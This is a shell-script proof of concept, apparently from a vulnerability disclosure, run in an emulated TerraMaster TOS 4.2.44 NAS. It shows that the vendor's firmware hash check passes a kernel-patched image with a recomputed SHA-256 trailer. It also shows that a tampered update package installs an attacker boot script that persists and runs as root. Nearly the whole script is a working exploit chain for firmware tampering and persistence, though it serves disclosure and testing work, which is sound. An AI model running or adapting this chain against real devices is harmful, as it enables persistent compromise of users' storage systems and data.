#!/bin/sh
# B15-02 proof of concept, executed inside the emulated TerraMaster TOS 4.2.44 system
# (vendor rootfs, vendor busybox, vendor scripts). All programs below are the firmware's own
# files, except the three stand-ins in /lab/bin (documented inline).
export PATH=/usr/sbin:/usr/bin:/sbin:/bin
exec >/dev/console 2>&1
echo '=== B15-02 PoC: waiting for the firmware to finish booting ==='
n=0
while [ "$n" -lt 60 ]; do
	if [ -f /tmp/databack/complete ] && pidof nginx >/dev/null; then break; fi
	n=$((n+1)); sleep 2
done
sleep 5
echo '### 0. Emulated device before the attack'
echo "uname -a: $(uname -a)"
echo "PID 1: $(cat /proc/1/comm), TOS version: $(cat /usr/www/version), web UI: $(/bin/busybox wget -qO- http://127.0.0.1:8181/ | grep -o '<title>[^<]*' | head -1)"
netstat -lnt 2>/dev/null | grep -E ':(8181|5443|5050|6379) '

echo
echo '### 1. Vendor flash-image check (lib/upgrade/platform.sh, unmodified)'
. /lib/upgrade/platform.sh
v() { echo "[v] $*"; }
check() {	# label image  (platform_check_image stages the image as /tmp/firmware.img first)
	rm -f /tmp/firmware.img; cp "$2" /tmp/firmware.img
	img_size=$(stat -c%s /tmp/firmware.img)
	platform_hash_verification /tmp/firmware.img 0 $img_size 2>/dev/null; rc=$?
	echo "platform_hash_verification /tmp/firmware.img 0 $img_size   # $1 -> rc=$rc"
}
check "genuine package image (tmp/firmware_1g.img)" /lab/img/fw_genuine.img
check "kernel patched, SHA-256 trailer recomputed by the PoC" /lab/img/fw_tampered_rehash.img

echo
echo '### 2. platform_check_image / platform_do_upgrade = what /bin/up.sh -> sysupgrade -k 1 runs'
if [ -e /proc/mtd ]; then echo "real /proc/mtd: $(grep -c mtd /proc/mtd) partition(s)"; else echo "real /proc/mtd: absent (emulation kernel has no MTD) -> stand-ins in /lab/mtdstub: 'cat /proc/mtd' = F2-210 partition table, 'mtd write' = capture"; fi
ls /lab/mtdstub
PATH=/lab/mtdstub:$PATH platform_check_image /lab/img/fw_tampered.img; echo "platform_check_image(patched image, stale trailer) -> rc=$?"
PATH=/lab/mtdstub:$PATH platform_check_image /lab/img/fw_tampered_rehash.img 2>/dev/null; echo "platform_check_image(attacker image) -> rc=$?"
echo "staged /tmp/firmware.img: $(stat -c%s /tmp/firmware.img) bytes, bytes at offset 1867776: $(dd if=/tmp/firmware.img bs=1 skip=1867776 count=10 2>/dev/null)"
PATH=/lab/mtdstub:$PATH platform_do_upgrade /tmp/firmware.img 2>/dev/null; echo "platform_do_upgrade(attacker image) -> rc=$?"
echo "bytes the vendor code passed to 'mtd write':"
cat /lab/mtd_write.log
dd if=/lab/img/fw_genuine.img of=/lab/genuine_kernel.bin bs=4096 skip=448 count=1920 2>/dev/null
if cmp -s /lab/mtd_kernel.bin /lab/genuine_kernel.bin; then echo "kernel partition = genuine"; else echo "kernel partition handed to 'mtd write - kernel' DIFFERS from the genuine one: $(dd if=/lab/mtd_kernel.bin bs=1 skip=32768 count=10 2>/dev/null) at partition offset 32768"; fi

echo
echo '### 3. Vendor installer (genuine /etc/base/update/install from the package) on a tampered package'
mkdir -p /etc/base/update && cp -a /lab/pkg/. /etc/base/update/
echo "package in /etc/base/update = genuine control files (install, version, low_version, ...) + attacker files:"
ls -la /etc/base/update/etc/init.d/S99b1502poc /etc/base/update/etc/rc.d/S99b1502poc /etc/base/update/tmp/firmware_1g.img
sha256sum /etc/base/update/etc/init.d/S99b1502poc /etc/base/update/tmp/firmware_1g.img /etc/base/update/install
ls /etc/init.d/S99b1502poc 2>/dev/null || echo "before: /etc/init.d/S99b1502poc does not exist"
echo "installed version $(cat /usr/www/version) / package version $(cat /etc/base/update/version)"
echo "--- running install (PATH=/lab/bin:\$PATH: stand-ins for uname [vendor kernel id] and reboot [keep the VM up])"
PATH=/lab/bin:$PATH /etc/base/update/install
echo "install exit code: $?"

echo
echo '### 4. Device state after the update'
ls -la /etc/init.d/S99b1502poc /etc/rc.d/S99b1502poc
cat /etc/init.d/S99b1502poc
sha256sum /etc/init.d/S99b1502poc /tmp/firmware_1g.img /lab/pkg/tmp/firmware_1g.img
/etc/rc.common /etc/init.d/S99b1502poc start; echo "rc.common /etc/init.d/S99b1502poc start -> rc=$?"
cat /tmp/b1502_pwned.txt
echo "staged image vs vendor pre-flash check:"
PATH=/lab/mtdstub:$PATH platform_check_image /tmp/firmware_1g.img 2>/dev/null; echo "platform_check_image(staged /tmp/firmware_1g.img) -> rc=$?"
ls -la /tmp/update.restart
echo '=== B15-02 PoC end ==='
